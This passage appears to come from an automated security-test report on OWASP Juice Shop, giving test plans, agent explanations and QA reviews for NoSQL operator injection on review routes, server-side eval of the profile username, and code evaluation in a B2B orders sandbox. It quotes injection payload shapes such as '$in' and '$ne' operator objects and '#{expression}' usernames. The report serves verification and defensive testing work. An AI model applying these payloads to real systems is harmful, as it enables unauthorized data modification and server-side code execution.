    and updates another author's review message, while a non-matching id leaves it unchanged.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: proof must be collected after the declared plan (VER-011): step 2 precedes the plan in step 6 and must be repeated. Agent's claim: PATCH /rest/products/reviews accepts a NoSQL operator object ({"$in":[...]}) as req.body.id, which is used unvalidated as the MongoDB _id filter with multi:true (routes/updateProductReviews.ts:18). As account-1 (not the review's author), sending id={"$in":["ATGBFAjpP2yCD2BQi"]} matched and modified basil@juice-sh.op's review (modified:1, review message overwritten to the marker vrf17484649, verified by GET read-back), while the false-control id={"$in":[non-matching marker]}} matched nothing (modified:0, review unchanged). This was reproduced twice (steps 9-12 and 19-22, plus the compound $in/$nin pairs at 13-16 and 23-26), establishing a stable true/false split driven purely by the injected operator, proving the ownership-check bypass and cross-author write.
```

**Other observations** (not verified)

```text
Route lacks any author/type check on req.body.id as described in the finding; operator injection lets account-1 overwrite another user's (basil@juice-sh.op) review content.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: the probe stopped at step 4, where the write carrying control 'break $regex #1' got HTTP 500 and an engine error in its answer; with observe_path the probe reads only the observing GET, so the write's own answer is no observation of it
Experiment without proof: the selected text is part of a sent value, so its presence may be an echo
Experiment without proof: the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 7 (observed). account-1 (not the author) sent a scalar id matching basil's review and received modified:1 with the write response itself showing basil's review updated, directly demonstrating absence of any author/ownership comparison at the filter even without the NoSQL operator.
QA interpretation from review 1. Step 9 (observed). Operator object id {$in:[basil's _id]} sent by account-1 produced modified:1 and updated basil's review in the same request/response, confirming the operator is accepted as the _id filter.
QA interpretation from review 1. Step 11 (observed). Negative control with a non-matching marker in $in produced modified:0 and no change, establishing a true/false split driven solely by the injected id value.
QA interpretation from review 1. Step 19 (observed). The positive/negative split (matching vs non-matching operator, steps 19/21) was reproduced in a second independent trial, satisfying the requirement for repeated observation across declared contexts.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-081"></a>
<details>
<summary>T-081: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 10
  path: /rest/products/reviews
  hypothesis: req.body.id is passed unsanitized into findOne/update filters; an object like {"$ne":-1} matches an
    arbitrary review instead of failing, proving NoSQL operator injection.
```

**Test agent's explanation** (not proof)

```text
Source confirms req.body.id flows unsanitized into findOne/update _id filters (routes/likeProductReviews.ts:25), matching the described sink. The Verifier's control-character probe on the 'id' JSON input (steps 4-8) showed no engine-error break/balance distinction, so the SQL/NoSQL error-probe path did not confirm. The declared request's only body field is 'id', which is simultaneously the injection target; VER-014 requires every write control to carry the finding marker in a fixed field or path, but there is no other field to carry it, and operator_challenge=nosql controls (baseline/positive/negative) would not carry the marker either, so plan_test correctly refused to generate controls (step 12). No executed request therefore demonstrates the operator-object bypass ({"$ne":...} matching an arbitrary review) with a marker-compliant write; only the inconclusive error-probe controls (steps 5-8) and the baseline review enumeration (step 3) are available as reference observations. Without a way to run marker-compliant generated controls for this single-field write, the behavioural-difference proof cannot be completed within the tool constraints.
```

**Other observations** (not verified)

```text
routes/likeProductReviews.ts:25 uses req.body.id directly in findOne/update filters with no type check, matching the described sink.
The write request body has only one field (id), which is both the candidate injection input and the only writable field, preventing marker placement required by VER-014 for generated NoSQL controls.
Control-character probe on 'id' (steps 5-8) produced consistent 400/404 status without any engine error signal distinguishing break from balance.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Derived request: POST /rest/products/reviews, resolved from the source before the test. Reason: server.ts:673 registers it for a handler of routes/likeProductReviews.ts
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). Engine-error probe with $regex break/balance variants produced consistent 400/404 without an engine_error flag, establishing no syntax-breaking behavioral difference was found for that probe.
QA interpretation from review 1. Step 12 (open). The direct operator-injection experiment ({"$ne":-1}) was refused by the harness due to the write-marker rule, leaving the core hypothesis (operator bypass of the _id filter) untested; whether an alternative construction using pre-existing distinguishable review ids could satisfy the marker rule remains open.
QA interpretation from review 2. Step 3 (observed). Enumerated two existing reviews for product 1 with distinct known _ids (admin's review and account-1's own review), usable as distinguishable controls for a boolean operator-injection test without needing a fresh injected marker literal.
QA interpretation from review 2. Step 12 (open). plan_test refused the operator_challenge template because generated controls would not carry the required write marker; no alternative plan using pre-existing distinguishable ids (per step 3) was attempted before concluding inconclusive.

The core hypothesis ({"$ne":-1}-style operator bypass of the intended single-document _id match) was never executed. plan_test refused the operator_challenge template over the VER-014 write-marker rule, but the agent did not try its own identified workaround: using the two pre-existing, already-enumerated review _ids from step 3 (admin's vs account-1's own) as baseline/negative controls, with positive={"$ne":"<own id>"}, checking whether the other review's likesCount changes instead of a fresh injected literal.
Follow-up question: Using the two review _ids already enumerated in step 3 as baseline and negative controls, can a boolean plan_test use positive={"$ne":"<account-1's own review id>"} to observe whether the admin's review likesCount increments, testing the operator-bypass hypothesis within the write-marker constraint?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-008"></a>
<details>
<summary>T-008: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 38
  path: /profile
  hypothesis: 'Username set to vrff84943bc#{expr} is eval()''d server-side on GET /profile, so arithmetic inside
    #{...} is computed and reflected in the rendered page username field.'
```

**Test agent's explanation** (not proof)

```text
The target username field is passed through eval() server-side: setting username to a marker-prefixed #{expr} via POST /profile and reading GET /profile produced response lengths that tracked the arithmetic result of the expression, consistently across two true/false pairs and two repeats, with baseline differing from both. This confirms server-side evaluation of attacker-controlled input at the sink in routes/userProfile.ts:65.
```

**Other observations** (not verified)

```text
Error-probe control characters (${, {{, <%, #) did not raise backend engine errors except #{ which returned HTTP 500, consistent with eval() throwing on malformed JS but not revealing a distinct SQL/template engine error class.
The eval() sink also compiles the result into a Pug template, consistent with the reported dual eval+SSTI mechanism.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-050"></a>
<details>
<summary>T-050: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 8
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 42
  path: /profile
  hypothesis: 'Stored username matching #{...} is passed to eval() on GET /profile; setting username to #{arithmetic
    expression} should cause the server to evaluate it and reflect the computed result in the profile page instead
    of the literal text.'
```

**Test agent's explanation** (not proof)

```text
The username is evaluated with eval() on the server when it matches #{...}. Setting username to #{4456*6892} vs #{4456+6892} produced consistently different response lengths (5127 vs 5124 bytes) across two repeated true/false pairs, matching the expected arithmetic evaluation difference, while the baseline differed again (5130). This confirms server-side code execution via eval on the stored username.
```

**Other observations** (not verified)

```text
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-049"></a>
<details>
<summary>T-049: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /b2b/v2/orders
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 20
  path: /b2b/v2/orders
  hypothesis: orderLinesData is passed to notevil's safeEval inside a vm context; if code evaluation injection is
    real, an arithmetic expression sent as orderLinesData should be evaluated server-side and the result observable,
    proving code execution beyond simple parsing.
- step: 34
  path: /b2b/v2/orders
  hypothesis: orderLinesData is evaluated by notevil but the computed result is never returned in the response;
    test whether a reference to an unknown vs known global name distinguishes evaluation (code runs) even though
    its numeric result is not observable.
```

**Test agent's explanation** (not proof)

```text
The route evaluates orderLinesData in a notevil vm context: unknown identifiers consistently cause a server error (500) while known globals evaluate without error (200), across two repeated control pairs (steps 35-42), proving code is actually evaluated server-side rather than merely parsed. However, the endpoint never returns the computed result or any observable side effect, so no exploitable sandbox escape or data exfiltration was demonstrated. This matches 'shown-without-exploit': evaluation confirmed, exploitation not.
```

**Other observations** (not verified)

```text
The 2-second vm timeout and notevil sandbox mechanism as described in the finding were not bypassed in this test; no RCE primitive beyond evaluation confirmation was demonstrated.
Experiment without proof: a syntax-breaking metacharacter raised an engine error but its balanced counterpart did too, so the break is not what caused it
Experiment without proof: fresh arithmetic results were not returned in the controls' answers
Experiment proof held: steps 35, 36, 37, 38, 39, 40, 41, 42
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 35 (observed). Unknown global identifier in orderLinesData caused a 500 error, while known globals (undefined, Number) returned 200, consistently reproduced across two repeated control pairs (steps 35-38 and 39-42) after the plan was declared in step 34.
QA interpretation from review 1. Step 43 (observed). The name-error control pair distinguishes evaluation (code actually runs server-side inside notevil/vm) from mere parsing, but the computed result is never returned in the response, so exploitation (data exfiltration or sandbox escape) remains unconfirmed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 39
  path: /profile
  hypothesis: 'Username field is eval()''d server-side when rendering /profile template (routes/userProfile.ts:90),
    so a crafted username like #{expr} executes arbitrary JS and the computed result is reflected back, proving
    code-evaluation injection.'
```

**Test agent's explanation** (not proof)

```text
The username field is persisted and then eval()'d server-side at routes/userProfile.ts:90-90ish when rendering /profile. A username of the form vrf27fa741e#{expression} causes the server to evaluate the JS expression and reflect its computed numeric result rather than the literal text. Boolean controls with two true/false expression pairs, each repeated twice, showed stable response-length classes matching the evaluated arithmetic result (multiplication vs addition), proving code evaluation injection rather than mere reflection.
```

**Other observations** (not verified)

```text
Control-character probe (steps 5-36) did not trigger an engine error, but the expression_template-based arithmetic proof (steps 40-59) confirmed server-side eval of attacker input.
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-035-input-compiled-as-template-source-http-2.png`.

```text
The remaining issues concern what the Verifier renders itself; the test agent cannot change them, so no correction round was started.

Open issues:
- T-035: The Verifier's 'All steps' summary line labels the multiplication expression as 'true condition' and the addition expression as 'false condition', but this is actually a template-injection code-evaluation test (product vs sum), not a boole…
```

</details>
